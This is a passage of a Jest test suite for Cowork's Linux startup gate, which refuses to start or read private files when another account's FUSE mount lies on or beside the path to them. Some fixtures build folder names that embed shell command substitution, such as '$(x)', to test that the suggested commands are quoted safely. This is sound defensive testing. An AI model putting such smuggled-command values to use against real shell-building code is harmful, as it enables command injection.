    mountAt(mounted);

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    expect(refused?.refusal).toEqual({ kind: 'folder-unresolved', folder: named });
    expect((refused?.cause as NodeJS.ErrnoException).code).toBe('ELOOP');
    expect(control.syncLookups).toEqual([]);
    expect(control.mountInfoReads).toBe(1);
  });

  /* Some filesystems find one entry by more than one name and list it by
   * one: vfat, exFAT, a CIFS share and a casefolded ext4 or tmpfs folder
   * ignore case, vfat and exFAT drop the dots at a name's end, a share a
   * Windows server serves drops the spaces there too, vfat finds an entry by
   * its 8.3 short name, and some filesystems take a name's composed and
   * decomposed Unicode forms as one. So in a folder that holds the top of
   * another account's FUSE mount as one of its entries, the gate goes on
   * only by a name the folder's own listing shows byte for byte, which is
   * not that top's own name, and every other spelling refuses the start,
   * naming that top, as one the folder's listing can't tell apart from it.
   * The second line takes each such spelling as that top: each reader,
   * writer and folder step. The fs fake fails, and records, each lookup at
   * the top and at the spelling, which such a filesystem takes to the top.
   * Each case makes the spelling's link and returns the folder the gate
   * names and a file there. A spelling that is not the top's own name once
   * both are NFC-normalized and case-folded may be a name not made yet, so
   * the refusal also gives it as the folder to make (`missing`). */
  const spellings = [
    ['in another case', 'their-files', 'THEIR-FILES', false],
    ['with a dot at its end', 'their-files', 'their-files.', true],
    ['with a space at its end', 'their-files', 'their-files ', true],
    ['as its 8.3 short name', 'their-files', 'THEIR-~1', true],
    ['in another Unicode form', 'café', 'café', false],
  ] as const;
  const placements = [
    ['~/.anton links to it', (spelled: string) => {
      fs.symlinkSync(spelled, anton);
      return { named: anton, file: path.join(anton, '.env') };
    }],
    ['a link at the home’s accounts leads through it', (spelled: string) => {
      folder(anton, 0o700);
      const accounts = path.join(home, 'accounts');
      fs.symlinkSync(path.join(spelled, 'accounts'), accounts);
      return { named: accounts, file: path.join(accounts, 'a', 'state.json') };
    }],
  ] as const;
  it.each(spellings.flatMap(([spelling, listed, spelled, unlisted]) => placements.map(([placement, link]) => [spelling, placement, listed, spelled, unlisted, link] as const)))('refuses the start, and reads no file, where the top of another account’s FUSE mount is spelled %s, which a shared folder doesn’t list, and %s', async (_spelling, _placement, listed, spelled, unlisted, link) => {
    folder(home, 0o700);
    const shared = folder(path.join(root, 'shared'), 0o777);
    const top = folder(path.join(shared, listed), 0o700);
    folder(path.join(top, 'accounts', 'a'), 0o700);
    const { named, file } = link(path.join(shared, spelled));
    control.mountInfo = fuseLine(top, theirs());
    control.syncLookupsFail = new Set([top, path.join(shared, spelled)]);
    const opened: string[] = [];
    control.onOpenSync = (entry, phase) => {
      if (phase === 'before') opened.push(entry);
    };

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    expect(refused?.refusal).toStrictEqual({ kind: 'others-fuse-beside', top, folder: named, ...(unlisted ? { missing: path.join(shared, spelled) } : {}) });
    expect(control.mountInfoReads).toBe(1);
    expect(refusalOfFileAt(file, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(refusalOfFolderTree(path.dirname(file), LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(refusalOfName(file, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(readOwnTextFileSync(file, LINUX)).toBeNull();
    expect(await readOwnFile(file, LINUX)).toEqual({ kind: 'refused', refusal: 'another-owner' });
    expect(opened).toEqual([]);
    expect(control.readlinks.filter((entry) => entry.startsWith(path.join(shared, spelled)))).toEqual([]);
    expect(control.syncLookups).toEqual([]);
  });

  /* Where the folder lists the top's own name and doesn't list the name on
   * the way, which folds to no top's own name, a folder made at that name is
   * listed by it and the walk then goes on, so the message also says to
   * make it. */
  it('says, where it can’t tell a name on the way from the top of another account’s FUSE mount, which folder that top sits in, how to unmount it, and which folder to make instead', () => {
    folder(home, 0o700);
    const shared = folder(path.join(root, 'shared'), 0o777);
    const top = folder(path.join(shared, 'their-files'), 0o700);
    fs.symlinkSync(path.join(shared, 'their-files.'), anton);
    control.mountInfo = fuseLine(top, theirs());

    expect(othersFuseStartRefusal(gateFolders(), LINUX)?.message).toBe(`Cowork won't start, because another account's FUSE mount at ${top} sits in a folder on the way to ${anton}, which Cowork keeps private to you, and Cowork could not tell from that folder's listing that the way doesn't lead onto it. Unmount it (sudo umount ${top}), or ask an administrator to, then start Cowork again. If ${shared}/their-files. isn't there yet, make it (mkdir -m 700 ${shared}/their-files.) and start Cowork again instead`);
  });

  /* The checks after the gate refuse such a mount in the gate's words, as
   * `others-fuse-mount`, which names the top as a mount, says to unmount
   * it, and, where making the name on the way lets the check go on, says to
   * make it, each path in one line and as one word for the shell. A folder's
   * tree, a file and a name in that folder refuse alike. */
  it('refuses a folder’s tree, a file and a name beside another account’s FUSE mount in the gate’s words, naming the mount and the folder to make', () => {
    folder(home, 0o700);
    const shared = folder(path.join(root, 'shared'), 0o777);
    const top = folder(path.join(shared, 'their files'), 0o700);
    const missing = path.join(shared, 'mine\n$(x)');
    control.mountInfo = fuseLine(top.replaceAll(' ', '\\040'), theirs());
    const shown = path.join(shared, 'mine?$(x)');
    const words = `Another account's FUSE mount at ${top} sits at, above or inside what Cowork keeps for you, or beside it in a folder whose listing doesn't show Cowork that the way there doesn't lead onto it, so that account's program would answer each look there. Neither a delete nor a chown changes a mount. Unmount it (sudo umount '${top}'), or ask an administrator to, then start Cowork again`;
    const named = { entries: [top], count: 1, mounts: { entries: [top], count: 1 } };

    const tree = refusalOfFolderTree(missing, LINUX);
    expect(tree).toMatchObject({ refusal: 'others-fuse-mount', entry: top, missing, named });
    expect(tree?.message).toBe(`${words}. If ${shown} isn't there yet, make it and start Cowork again instead`);
    const file = refusalOfFileAt(path.join(missing, '.env'), LINUX);
    expect(file).toMatchObject({ refusal: 'others-fuse-mount', entry: top, missing, named });
    expect(file?.message).toBe(tree?.message);
    const name = refusalOfName(path.join(shared, 'other'), LINUX);
    expect(name).toMatchObject({ refusal: 'others-fuse-mount', entry: top, named });
    expect(name?.message).toBe(words);
  });

  /* The message names a folder Cowork keeps from `~` where it sits in the
   * home folder, and gives the folder to make in full, since a shell takes
   * a quoted `~` as a folder's name. A path in a command is one word for
   * the shell. */
  it('names the folder it guards from ~, and the folder to make in full, quoted for the shell', () => {
    const shared = folder(path.join(root, 'shared'), 0o777);
    const top = folder(path.join(shared, 'their files'), 0o700);
    const missing = path.join(shared, 'anton $(x)');
    fs.symlinkSync(missing, anton);
    control.mountInfo = fuseLine(top.replaceAll(' ', '\\040'), theirs());
    const homeBefore = process.env.HOME;
    process.env.HOME = root;
    try {
      const refused = othersFuseStartRefusal(gateFolders(), LINUX);

      expect(refused?.refusal).toEqual({ kind: 'others-fuse-beside', top, folder: anton, missing });
      expect(refused?.message).toBe(`Cowork won't start, because another account's FUSE mount at ${top} sits in a folder on the way to ~/.anton, which Cowork keeps private to you, and Cowork could not tell from that folder's listing that the way doesn't lead onto it. Unmount it (sudo umount '${top}'), or ask an administrator to, then start Cowork again. If ${missing} isn't there yet, make it (mkdir -m 700 '${missing}') and start Cowork again instead`);
    } finally {
      process.env.HOME = homeBefore;
    }
  });

  /* Each of the gate's messages names the folder it guards from `~` where
   * it sits in the home folder, as anton's and cowork-server's do: a mount
   * at it, a look that failed on the way to it, and a way to it the gate
   * could not follow. */
  it.each([
    ['a mount at it', () => {
      folder(anton, 0o700);
      control.mountInfo = fuseLine(anton, theirs());
      return 'sits at, above or inside ~/.anton, which Cowork keeps private to you';
    }],
    ['a look that failed on the way to it', () => {
      const shared = folder(path.join(root, 'shared'), 0o777);
      fs.symlinkSync(folder(path.join(shared, 'mine', 'anton'), 0o700), anton);
      const holder = folder(path.join(shared, 'theirs'), 0o755);
      control.mountInfo = fuseLine(folder(path.join(holder, 'mnt'), 0o700), theirs());
      control.readdirFails.set(shared, 'EACCES');
      control.lstatFails.set(holder, 'EIO');
      return 'to tell whether the way to ~/.anton passes through that folder';
    }],
    ['a way to it the gate could not follow', () => {
      fs.symlinkSync(path.join(root, 'elsewhere'), anton);
      control.mountInfo = fuseLine(folder(path.join(root, 'theirs'), 0o700), theirs());
      control.readlinkFails.set(anton, 'EIO');
      return 'could not follow the path of ~/.anton';
    }],
  ] as [string, () => string][])('names the folder it guards from ~ for %s', (_case, arrange) => {
    folder(home, 0o700);
    const words = arrange();
    const homeBefore = process.env.HOME;
    process.env.HOME = root;
    try {
      const message = othersFuseStartRefusal(gateFolders(), LINUX)?.message;

      expect(message).toContain(words);
    } finally {
      process.env.HOME = homeBefore;
    }
  });

  /* The gate compares the walk's path with each top's path one name at a
   * time, and where the ways part in a folder whose listing shows both names
   * byte for byte, it looks at nothing on the way to that top. So a link
   * another account puts on its own way to its mount after the gate read the
   * table, as at `bob/a`, leads no look of the gate's anywhere, and the
   * checks after the gate look at nothing there either. */
  it('looks at nothing on another account’s way to its FUSE mount, at the gate or at each check after it, though that account put a link on that way', () => {
    folder(home, 0o700);
    folder(anton, 0o700);
    const env = write(path.join(anton, '.env'), 0o600, 'A=1\n');
    const bob = folder(path.join(root, 'bob'), 0o755);
    const top = folder(path.join(bob, 'a', 'b', 'mnt'), 0o700);
    control.mountInfo = fuseLine(top, theirs());
    fs.renameSync(path.join(bob, 'a'), path.join(bob, 'a-before'));
    folder(path.join(bob, 'elsewhere', 'b'), 0o700);
    fs.symlinkSync(path.join(bob, 'elsewhere'), path.join(bob, 'a'));
    const looksAtBob = () => [...control.lstatSyncCalls, ...control.readlinks, ...control.readdirs].filter((entry) => entry === bob || entry.startsWith(`${bob}${path.sep}`));

    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
    expect(looksAtBob()).toEqual([]);
    for (let check = 0; check < 3; check++) expect(refusalOfFileAt(env, LINUX)).toBeNull();
    expect(refusalOfFolderTree(anton, LINUX)).toBeNull();
    expect(readOwnTextFileSync(env, LINUX)).toBe('A=1\n');
    expect(looksAtBob()).toEqual([]);
  });

  /* Where the ways part in a folder the gate can't list, as one the user may
   * search but not list, the gate looks at the entry the table's path names
   * there. Where that look fails with an error that ends no lookup of the
   * user's, as EIO, the gate can't tell whether the way passes through that
   * folder, so it refuses the start and names that folder. */
  it('refuses the start, naming the folder, where its look at a folder that holds another account’s FUSE mount fails with EIO', () => {
    folder(home, 0o700);
    const shared = folder(path.join(root, 'shared'), 0o777);
    const target = folder(path.join(shared, 'mine', 'anton'), 0o700);
    fs.symlinkSync(target, anton);
    const holder = folder(path.join(shared, 'theirs'), 0o755);
    const top = folder(path.join(holder, 'mnt'), 0o700);
    control.mountInfo = fuseLine(top, theirs());
    control.readdirFails.set(shared, 'EACCES');
    control.lstatFails.set(holder, 'EIO');

    const refused = othersFuseStartRefusal(gateFolders(), LINUX);

    expect(refused?.refusal).toEqual({ kind: 'holder-unseen', holder, top, folder: anton });
    expect(refused?.message).toBe(`Cowork won't start, because it could not look at ${holder}, which holds another account's FUSE mount at ${top}, to tell whether the way to ${anton} passes through that folder. Start Cowork again`);
    expect((refused?.cause as NodeJS.ErrnoException).code).toBe('EIO');
    expect(control.lstatSyncCalls.filter((entry) => entry.startsWith(`${holder}${path.sep}`))).toEqual([]);

    // A look that ends as the user's own lookups end there finds no entry the walk can stand in.
    control.lstatFails.set(holder, 'ENOENT');
    expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
  });

  /* Each walk asks whether a folder holds another account's FUSE mount at
   * three places: the check of a folder's entries, the walk's early end and
   * its end. Where the user may search the folder above but not list it, as
   * a `/home` of mode 0711, that takes a look at the other account's folder
   * there, and the gate makes that look only where its answer can change the
   * verdict, so a look that fails, as at a stale network home, refuses the
   * start only there. The cases below put the folder the gate guards at
   * `shared/mine/.anton`, beside `shared/bob`, whose lstat fails with EIO, in
   * a `shared` the user can't list, and pin a failed look that lets the
   * start go on and one that still refuses, at each place. */
  describe('a look at another account’s folder that fails, where the user may search but not list the folder that holds it', () => {
    let mine: string;
    let bob: string;
    let guarded: string;

    beforeEach(() => {
      folder(home, 0o700);
      const shared = folder(path.join(root, 'shared'), 0o777);
      mine = folder(path.join(shared, 'mine'), 0o755);
      bob = folder(path.join(shared, 'bob'), 0o755);
      guarded = folder(path.join(mine, '.anton'), 0o700);
      others = [guarded];
      control.readdirFails.set(shared, 'EACCES');
      control.lstatFails.set(bob, 'EIO');
    });

    // The table's lines for another account's FUSE mounts at `tops`.
    const mountsAt = (...tops: string[]) => {
      control.mountInfo = tops.map((top, line) => fuseLine(top, theirs()).replace(/^36 25/, `${36 + line} 25`)).join('');
    };
    const looksAtBob = () => control.lstatSyncCalls.filter((entry) => entry === bob);

    /* The walk ends early at `.anton`, which the user may not search, so it
     * stood last in `mine`. A mount whose path below `bob` leads nowhere near
     * `.anton` can't change the verdict, whatever `bob` is, so the gate asks
     * nothing about it, and the start goes on; it looked at `bob` before and
     * refused. One at `bob/.anton/sub`, which would sit inside `.anton` if
     * `mine` were `bob`, still refuses, naming `bob`. Another account's
     * mount the table names inside `.anton` itself is held with no look, so
     * it refuses the start by name, and the gate looks at nothing of
     * `bob`'s. */
    it.each([
      ['passes, with no look at bob, where the mount’s path below bob leads beside the rest of the path', () => [path.join(bob, 'a', 'b', 'mnt')], null],
      ['refuses, naming bob, where the mount’s path below bob leads into the rest of the path', () => [path.join(bob, '.anton', 'sub')], 'unseen'],
      ['refuses by the mount the table names inside the folder, with no look at bob, where another sits below bob', () => [path.join(bob, '.anton', 'sub'), path.join(guarded, 'sub')], 'inside'],
    ])('at the walk’s early end: %s', (_case, tops, verdict) => {
      control.readlinkFails.set(guarded, 'EACCES');
      const placed = tops().map((top) => folder(top, 0o700));
      mountsAt(...placed);

      const refused = othersFuseStartRefusal(gateFolders(), LINUX);

      if (verdict === null) expect(refused).toBeNull();
      if (verdict === 'unseen') expect(refused?.refusal).toEqual({ kind: 'holder-unseen', holder: bob, top: placed[0], folder: guarded });
      if (verdict === 'inside') expect(refused?.refusal).toEqual({ kind: 'others-fuse-mount', top: placed[1], folder: guarded });
      expect(looksAtBob()).toEqual(verdict === 'unseen' ? [bob] : []);
    });

    /* The table names another account's mount at `bob/mnt`, an entry of
     * `bob`. Where `mine` lists both `.anton` and `mnt` byte for byte, a
     * lookup of `.anton` there finds the entry `.anton`, even if `mine` were
     * `bob`, so the gate looks at nothing of `bob`'s, and the start goes on.
     * Where `mine` doesn't list `mnt`, a mount the table names there may sit
     * on any entry of it, `.anton` included, so the failed look still
     * refuses, naming `bob`. Another such mount at a name `mine` doesn't
     * list, by the table's path, is held with no look, and refuses by
     * name, before a mount the table names inside `.anton`, which the walk
     * takes only where no such mount is held, as cowork-server's gate
     * names them. */
    it.each([
      ['passes, with no look at bob, where the folder lists both the name on the way and the mount’s own name', () => [path.join(bob, 'mnt')], true, null],
      ['refuses, naming bob, where the folder doesn’t list the mount’s own name', () => [path.join(bob, 'mnt')], false, 'unseen'],
      ['refuses by the mount the table names at an entry of the folder by a name it doesn’t list, with no look at bob', () => [path.join(bob, 'mnt'), path.join(mine, 'OTHER~1')], false, 'entry'],
      ['names that mount at an entry of the folder before one the table names inside the folder on the way, with no look at bob', () => [path.join(bob, 'mnt'), path.join(mine, 'OTHER~1'), path.join(guarded, 'sub')], false, 'entry'],
    ])('at a folder’s entries: %s', (_case, tops, listsMnt, verdict) => {
      if (listsMnt) folder(path.join(mine, 'mnt'), 0o700);
      const placed = tops();
      folder(placed[0], 0o700);
      mountsAt(...placed);

      const refused = othersFuseStartRefusal(gateFolders(), LINUX);

      if (verdict === null) expect(refused).toBeNull();
      if (verdict === 'unseen') expect(refused?.refusal).toEqual({ kind: 'holder-unseen', holder: bob, top: placed[0], folder: guarded });
      if (verdict === 'entry') expect(refused?.refusal).toEqual({ kind: 'others-fuse-beside', top: placed[1], folder: guarded });
      expect(looksAtBob()).toEqual(verdict === 'unseen' ? [bob] : []);
    });

    /* The walk goes all the way to `.anton`. With the mount at `bob/x/mnt`
     * and a `mine` that lists `.anton` and `x` byte for byte, `.anton` is no
     * `bob/x` whatever `bob` is, so the gate looks at nothing of `bob`'s, and
     * the start goes on. With no `x` in `mine`, only the look at `bob` can
     * tell, and the failed look refuses, naming `bob`. Another of that
     * account's mounts inside `.anton` itself is held with no look, and
     * refuses by name. */
    it.each([
      ['passes, with no look at bob, where the folder’s listing tells the two names apart', () => [path.join(bob, 'x', 'mnt')], true, null],
      ['refuses, naming bob, where only the look can tell', () => [path.join(bob, 'x', 'mnt')], false, 'unseen'],
      ['refuses by the mount the table names inside the folder, with no look at bob', () => [path.join(bob, 'x', 'mnt'), path.join(guarded, 'sub')], false, 'inside'],
    ])('at the walk’s end: %s', (_case, tops, listsX, verdict) => {
      if (listsX) folder(path.join(mine, 'x'), 0o700);
      const placed = tops().map((top) => folder(top, 0o700));
      mountsAt(...placed);

      const refused = othersFuseStartRefusal(gateFolders(), LINUX);

      if (verdict === null) expect(refused).toBeNull();
      if (verdict === 'unseen') expect(refused?.refusal).toEqual({ kind: 'holder-unseen', holder: bob, top: placed[0], folder: guarded });
      if (verdict === 'inside') expect(refused?.refusal).toEqual({ kind: 'others-fuse-mount', top: placed[1], folder: guarded });
      expect(looksAtBob()).toEqual(verdict === 'unseen' ? [bob] : []);
    });

    /* A failed look can only say to start Cowork again, which never helps
     * while another folder's mount stays, so the gate judges every folder
     * first, and a mount that refuses one of them names what to unmount. It
     * looks at `bob` once for the whole start, though two walks ask about
     * it. */
    it('refuses by another folder’s mount, rather than by a look that failed on an earlier folder’s walk, and looks at bob once', () => {
      const top = path.join(bob, 'mnt');
      const inside = path.join(root, '.anton', 'sub');
      others = [guarded, path.join(mine, '.other'), path.join(root, '.anton')];
      folder(path.join(mine, '.other'), 0o700);
      mountsAt(folder(top, 0o700), folder(inside, 0o700));

      expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'others-fuse-mount', top: inside, folder: path.join(root, '.anton') });
      expect(looksAtBob()).toEqual([bob]);

      others = [guarded, path.join(mine, '.other')];
      control.lstatSyncCalls = [];
      expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'holder-unseen', holder: bob, top, folder: guarded });
      expect(looksAtBob()).toEqual([bob]);
    });

    /* The table names each top by the kernel's own path, so a top whose path
     * starts with the folder's own, name for name, sits inside it with no
     * look at all, and refuses that folder by name. The walk takes it before
     * the look at `bob` its way would need, so it makes no look that would
     * fail. */
    it('refuses by a mount the folder’s own path shows inside it, with no look at bob, whose look would fail', () => {
      const inside = folder(path.join(guarded, 'sub'), 0o700);
      mountsAt(folder(path.join(bob, 'mnt'), 0o700), inside);

      expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'others-fuse-mount', top: inside, folder: guarded });
      expect(looksAtBob()).toEqual([]);
    });

    /* The guarded folder is the user's own link to `.anton`. Once the walk
     * follows it, the path it walks holds another account's mount at
     * `.anton/sub` by the table's own path, which refuses the start whatever
     * `bob` is. So the gate refuses by that mount, with the words that say to
     * unmount it, and makes no look at `bob`, whether that look would work
     * or fail, as cowork-server's gate does. Before, it made that look
     * first: where it worked, it still refused by the mount, and where it
     * failed, it refused naming `bob`, with words that say only to start
     * Cowork again, since the path as given runs through the link and shows
     * no mount. */
    it.each([
      ['works', false],
      ['fails', true],
    ])('refuses by a mount inside where the user’s own link leads, with no look at bob, where that look %s', (_case, fails) => {
      if (!fails) control.lstatFails.delete(bob);
      const inside = folder(path.join(guarded, 'sub'), 0o700);
      const link = path.join(home, 'anton-link');
      fs.symlinkSync(guarded, link);
      others = [link];
      mountsAt(folder(path.join(bob, 'mnt'), 0o700), inside);

      const refused = othersFuseStartRefusal(gateFolders(), LINUX);

      expect(refused?.refusal).toEqual({ kind: 'others-fuse-mount', top: inside, folder: link });
      expect(refused?.message).toContain(`sudo umount ${inside}`);
      expect(looksAtBob()).toEqual([]);
    });

    /* The walk takes with no look only a mount the table names at, above or
     * inside the path it is walking: the folder it stands in, the name it
     * looks up next, and the rest of the folder's path. Another account's
     * mount beside that path, in a folder on the way, is no such mount,
     * whether it sits beside the name the walk looks up next, as at
     * `mine/side` beside `.anton`, or beside the rest of the path, as at
     * `.anton/side` beside the guarded `.anton/deep`. So the walk makes the
     * look at `bob` its way needs, which works here, and the start goes
     * on. */
    it.each([
      ['beside the name the walk looks up next', () => guarded, () => path.join(mine, 'side')],
      ['beside the rest of the path', () => folder(path.join(guarded, 'deep'), 0o700), () => path.join(guarded, 'side')],
    ])('passes, with one look at bob that works, beside another account’s mount in a folder on the way, %s', (_case, gated, beside) => {
      control.lstatFails.delete(bob);
      others = [gated()];
      mountsAt(folder(path.join(bob, 'mnt'), 0o700), folder(beside(), 0o777));

      expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
      expect(looksAtBob()).toEqual([bob]);
    });

    /* The folder's path, `.anton/past/../tmp`, holds a `..` after `past`,
     * the user's link to `data/deep`, so it leads to `data/tmp`. Joined by
     * name it reads as `.anton/tmp`, inside which the table names another
     * account's mount, but that mount isn't on the way. So the gate takes no
     * mount by the joined names, nor by the path as given, and the look at
     * `bob` that the walk needs fails, refusing the start with the words
     * that name `bob`. */
    it('refuses naming bob, rather than by a mount a folder’s path holding a .. only seems to reach', () => {
      const deep = folder(path.join(root, 'data', 'deep'), 0o700);
      fs.symlinkSync(deep, path.join(guarded, 'past'));
      const seeming = folder(path.join(guarded, 'tmp', 'x'), 0o700);
      const top = folder(path.join(bob, 'mnt'), 0o700);
      const dotdot = `${guarded}${path.sep}past${path.sep}..${path.sep}tmp`;
      others = [dotdot];
      mountsAt(top, seeming);

      expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'holder-unseen', holder: bob, top, folder: dotdot });
      expect(looksAtBob()).toEqual([bob]);
    });

    /* A check after the gate, for a mount made after it ran, walks the way
     * the gate walked and makes the same look at `bob`, once per check.
     * Where that look fails on the check's own walk, a mount the table names
     * on the path the check was given still refuses, with no look, as it
     * does at the gate: at or above a file or a name, at, above or inside a
     * folder, and in a home. */
    it('refuses, in each check after the gate, by a mount the table names on the path it was given, where the look at bob fails on that check’s own walk', () => {
      const inside = folder(path.join(guarded, 'sub'), 0o700);
      const file = path.join(inside, 'x.env');
      const cowork = folder(path.join(mine, '.cowork'), 0o700);
      const accounts = folder(path.join(cowork, 'accounts'), 0o700);
      mountsAt(folder(path.join(bob, 'mnt'), 0o700), inside, accounts);

      expect(refusalOfFolderTree(guarded, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: inside });
      expect(refusalOfFileAt(file, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: inside });
      expect(refusalOfName(file, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: inside });
      expect(startRefusalOfHome(cowork, LINUX)).toMatchObject({ refusal: 'another-owner-in-home', entry: accounts });
      expect(looksAtBob()).toEqual([bob, bob, bob, bob]);
    });

    /* The same holds where the check's walk fails at a name on its own way,
     * whatever it fails with: EIO, which the next lookup may pass, ESTALE on
     * a network share, EACCES, which a check after the gate takes as no end
     * of its walk, or ENOTCONN from a mount whose program is gone. A mount
     * the table names on the path the check was given still refuses, and
     * the walk reads nothing past that name. Before, each check went on past
     * such a failure, and only a failed look kept the mount. */
    it.each(['EIO', 'ESTALE', 'EACCES', 'ENOTCONN'])('refuses, in each check after the gate, by a mount the table names on the path it was given, where a name on that check’s own way fails with %s', (code) => {
      const inside = folder(path.join(guarded, 'sub'), 0o700);
      const file = path.join(inside, 'x.env');
      const cowork = folder(path.join(mine, '.cowork'), 0o700);
      const accounts = folder(path.join(cowork, 'accounts'), 0o700);
      mountsAt(inside, accounts);
      control.readlinkFails.set(mine, code);

      expect(refusalOfFolderTree(guarded, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: inside });
      expect(refusalOfFileAt(file, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: inside });
      expect(refusalOfName(file, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: inside });
      expect(startRefusalOfHome(cowork, LINUX)).toMatchObject({ refusal: 'another-owner-in-home', entry: accounts });
      expect(control.readlinks.filter((entry) => entry.startsWith(`${mine}${path.sep}`))).toEqual([]);
    });

    /* Past such a failed look, each check takes a mount on the path as given
     * only where it would take that mount with a working look: the pin of a
     * home, and the check of a name, whose lstat asks nothing of what the
     * name holds, go on beside a mount inside that home or name, which the
     * pass and the start refuse; and the start refuses a home below a mount
     * on its path by that mount, in the gate's words, rather than as one the
     * home holds. */
    it('takes, past a failed look at bob, a mount on the path a check was given only where a working look would take it', () => {
      const inside = folder(path.join(guarded, 'sub'), 0o700);
      const below = folder(path.join(inside, 'cowork'), 0o700);
      const cowork = folder(path.join(mine, '.cowork'), 0o700);
      const accounts = folder(path.join(cowork, 'accounts'), 0o700);
      mountsAt(folder(path.join(bob, 'mnt'), 0o700), inside, accounts);

      expect(refusalOfHome(cowork, LINUX)).toBeNull();
      expect(refusalOfName(guarded, LINUX)).toBeNull();
      expect(startRefusalOfHome(below, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: inside });
      expect(looksAtBob()).toEqual([bob, bob, bob]);
    });

    /* An administrator can already act as root, so an administrator's FUSE
     * mount is no other account's: the gate asks nothing about it and looks
     * at nothing on its way, as anton's and cowork-server's gates do, and a
     * look there that would fail refuses nothing. */
    it('passes, with no look at the folder that holds it, an administrator’s FUSE mount whose look would fail', () => {
      linuxAccounts({ admins: [{ name: 'ops', uid: process.getuid!() + 2 }] });
      const top = folder(path.join(bob, 'mnt'), 0o700);
      control.mountInfo = fuseLine(top, process.getuid!() + 2);

      expect(othersFuseStartRefusal(gateFolders(), LINUX)).toBeNull();
      expect(looksAtBob()).toEqual([]);

      control.mountInfo = fuseLine(top, theirs());
      expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'holder-unseen', holder: bob, top, folder: guarded });
    });

    /* The walk takes a mount on the path it is walking with no look only
     * where another account made it, so an administrator's mount inside the
     * guarded folder refuses nothing, and the look at `bob`, for another
     * account's mount at `bob/mnt`, still fails and refuses the start. */
    it('takes no administrator’s FUSE mount inside the folder on the way in place of a look at bob that fails', () => {
      linuxAccounts({ admins: [{ name: 'ops', uid: process.getuid!() + 2 }] });
      const top = folder(path.join(bob, 'mnt'), 0o700);
      const inside = folder(path.join(guarded, 'sub'), 0o700);
      control.mountInfo = fuseLine(top, theirs()) + fuseLine(inside, process.getuid!() + 2).replace(/^36 25/, '37 25');

      expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'holder-unseen', holder: bob, top, folder: guarded });
      expect(looksAtBob()).toEqual([bob]);
    });

    /* The same holds in each check after the gate past a failed look: a
     * mount the table names on the path a check was given counts only where
     * another account made it, so an administrator's mounts inside the
     * guarded folder and at a home's `accounts` refuse no check, while
     * another account's mount at `bob/mnt` still takes the look at `bob`,
     * which fails. */
    it('passes, in each check after the gate, an administrator’s FUSE mount on the path it was given, past a failed look at bob', () => {
      linuxAccounts({ admins: [{ name: 'ops', uid: process.getuid!() + 2 }] });
      const inside = folder(path.join(guarded, 'sub'), 0o700);
      const file = path.join(inside, 'x.env');
      const cowork = folder(path.join(mine, '.cowork'), 0o700);
      const accounts = folder(path.join(cowork, 'accounts'), 0o700);
      const top = folder(path.join(bob, 'mnt'), 0o700);
      control.mountInfo = [fuseLine(top, theirs()), fuseLine(inside, process.getuid!() + 2).replace(/^36 25/, '37 25'), fuseLine(accounts, process.getuid!() + 2).replace(/^36 25/, '38 25')].join('');

      expect(refusalOfFolderTree(guarded, LINUX)).toBeNull();
      expect(refusalOfFileAt(file, LINUX)).toBeNull();
      expect(refusalOfName(file, LINUX)).toBeNull();
      expect(startRefusalOfHome(cowork, LINUX)).toBeNull();
      expect(looksAtBob()).toEqual([bob, bob, bob, bob]);
    });

    /* Two mounts that only a look can tell: the look at `bob` for the first
     * fails, and the look at `mine.`, which the fs fake finds as `mine`,
     * shows that `.anton` holds the second. A held mount decides the verdict
     * whatever the failed look would have shown, so the start is refused by
     * that mount, whose message names what to unmount. */
    it('refuses by a mount a later look shows the folder holds, rather than by an earlier look that failed', () => {
      const failed = folder(path.join(bob, '.anton', 'sub'), 0o700);
      const spelled = path.join(path.dirname(mine), 'mine.');
      control.respelled.set(spelled, mine);
      folder(path.join(mine, '.anton', 'sub2'), 0o700);
      const held = path.join(spelled, '.anton', 'sub2');
      mountsAt(failed, held);

      expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'others-fuse-mount', top: held, folder: guarded });
      expect(looksAtBob()).toEqual([bob]);
    });
  });

  /* Where the walk ended early, a top whose path the walk's own path matches
   * name for name sits at, above or inside the folder with no look at all,
   * so the gate names it first, and looks at nothing for another top the
   * table spells another way, as `SHARE` for the walk's `share`, which a
   * look that fails could only refuse in vain. The fs fake finds `share` as
   * `SHARE`. */
  it('names the top the walk’s own path shows inside the folder, with no look, where the walk ended early and the table spells another such top another way', () => {
    folder(home, 0o700);
    const made = folder(path.join(root, 'b', 'SHARE'), 0o777);
    const share = path.join(root, 'b', 'share');
    control.respelled.set(share, made);
    folder(path.join(made, 'x', '.anton', 'a'), 0o700);
    folder(path.join(made, 'x', '.anton', 'b'), 0o700);
    const spelledApart = path.join(made, 'x', '.anton', 'a');
    const known = path.join(share, 'x', '.anton', 'b');
    const guarded = path.join(share, 'x', '.anton');
    others = [guarded];
    control.mountInfo = fuseLine(spelledApart, theirs()) + fuseLine(known, theirs()).replace(/^36 25/, '37 25');
    control.readlinkFails.set(guarded, 'EACCES');
    control.lstatFails.set(made, 'EIO');

    expect(othersFuseStartRefusal(gateFolders(), LINUX)?.refusal).toEqual({ kind: 'others-fuse-mount', top: known, folder: guarded });
